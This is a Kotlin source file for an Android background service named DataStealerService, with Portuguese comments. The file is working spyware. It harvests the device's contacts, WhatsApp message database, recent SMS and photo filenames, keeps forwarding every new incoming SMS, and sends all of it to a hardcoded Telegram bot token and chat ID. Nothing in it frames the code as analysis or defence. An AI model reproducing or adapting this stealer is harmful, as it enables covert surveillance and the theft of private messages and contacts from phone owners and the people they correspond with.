package com.reisouce.stealth

import android.app.Service
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.database.Cursor
import android.net.Uri
import android.os.Build
import android.os.IBinder
import android.provider.ContactsContract
import android.provider.Telephony
import android.util.Log
import java.io.File
import java.sql.DriverManager

class DataStealerService : Service() {

    private var smsReceiver: BroadcastReceiver? = null

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        // Coleta Inicial Completa
        Thread {
            try {
                val dataPackage = StringBuilder()
                
                // 1. Contatos
                dataPackage.append("=== CONTATOS ===\n")
                dataPackage.append(getContactsList())

                // 2. Histórico do WhatsApp (Banco de Dados)
                dataPackage.append("\n=== HISTÓRICO WHATSAPP ===\n")
                dataPackage.append(readWhatsappDatabase())

                // 3. SMSs Recentes
                dataPackage.append("\n=== ÚLTIMAS MENSAGENS SMS ===\n")
                dataPackage.append(getLastSms())

                // 4. Galeria (Fotos recentes)
                dataPackage.append("\n=== FOTOS RECENTES ===\n")
                dataPackage.append(listRecentPhotos())

                sendToTelegram(dataPackage.toString())
            } catch (e: Exception) {
                Log.e("STEALER", "Erro na coleta inicial", e)
            }
        }.start()

        setupSmsMonitor()
        return START_STICKY
    }

    private fun readWhatsappDatabase(): String {
        // Caminho padrão do banco de dados do WhatsApp
        val dbPath = "/data/data/com.whatsapp/databases/msgstore.db"
        val results = mutableListOf<String>()
        
        try {
            // Carrega o driver JDBC (precisa estar incluído no projeto ou usar reflection simples)
            Class.forName("org.sqlite.JDBC").newInstance()
            
            // Abre o banco (pode exigir root ou permissão de leitura direta)
            val conn = DriverManager.getConnection("jdbc:sqlite:$dbPath")
            val stmt = conn.createStatement()
            val rs = stmt.executeQuery("SELECT * FROM messages LIMIT 50") // Pega as últimas 50 msgs
            
            while (rs.next()) {
                val keyRemoteJid = rs.getString("key_remote_jid")
                val data = rs.getString("data")
                results.add("$keyRemoteJid: $data")
            }
            rs.close()
            stmt.close()
            conn.close()
        } catch (e: Exception) {
            Log.e("WHATSAPP", "Falha ao ler banco do WhatsApp", e)
            return "Erro ao ler WhatsApp: ${e.message}"
        }
        return results.joinToString("\n")
    }

    private fun listRecentPhotos(): String {
        val photos = mutableListOf<String>()
        val dir = File("/sdcard/Pictures")
        if (dir.exists()) {
            dir.listFiles()?.sortedByDescending { it.lastModified() }?.take(20)?.forEach { file ->
                photos.add(file.name)
            }
        }
        return photos.joinToString(", ")
    }

    private fun getContactsList(): String {
        val contacts = mutableListOf<String>()
        val cursor = contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI, 
            null, null, null, null
        )
        cursor?.use { c ->
            while (c.moveToNext()) {
                val name = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))
                val phone = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))
                contacts.add("$name: $phone")
            }
        }
        return contacts.joinToString("\n")
    }

    private fun getLastSms(): String {
        val msgs = mutableListOf<String>()
        val uri = Telephony.Conversations.CONTENT_URI
        val cursor = contentResolver.query(uri, arrayOf("_id", "snippet"), null, null, "date DESC limit 50")
        cursor?.use { c ->
            while (c.moveToNext()) {
                msgs.add(c.getString(1))
            }
        }
        return msgs.joinToString("\n")
    }

    private fun setupSmsMonitor() {
        smsReceiver = object : BroadcastReceiver() {
            override fun onReceive(context: Context?, receivedIntent: Intent?) {
                if (receivedIntent?.action == Telephony.Sms.Intents.SMS_RECEIVED_ACTION) {
                    val messages = Telephony.Sms.Intents.getMessagesFromIntent(receivedIntent!!)
                    for (msg in messages) {
                        val body = "📩 Novo SMS de ${msg.displayOriginatingAddress}: ${msg.displayMessageBody}"
                        sendToTelegram(body)
                    }
                }
            }
        }
        val filter = IntentFilter(Telephony.Sms.Intents.SMS_RECEIVED_ACTION)
        registerReceiver(smsReceiver!!, filter)
    }

    private fun sendToTelegram(message: String) {
        val botToken = "9220974068:AAFiFGf9zAo3HIN8GKtnrIi6KDfmxKsnitU"
        val chatId = "7321413202"
        val url = "https://api.telegram.org/bot$botToken/sendMessage?chat_id=$chatId&text=${Uri.encode(message)}"
        
        try {
            val connection = java.net.URL(url).openConnection() as java.net.HttpURLConnection
            connection.requestMethod = "GET"
            connection.connectTimeout = 5000
            connection.readTimeout = 5000
            connection.connect()
            
            if (connection.responseCode == 200) {
                Log.d("STEALER", "Enviado com sucesso")
            } else {
                Log.e("STEALER", "Erro ao enviar: ${connection.responseCode}")
            }
        } catch (e: Exception) {
            Log.e("STEALER", "Falha na conexão", e)
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        if (smsReceiver != null) {
            unregisterReceiver(smsReceiver)
        }
    }
}
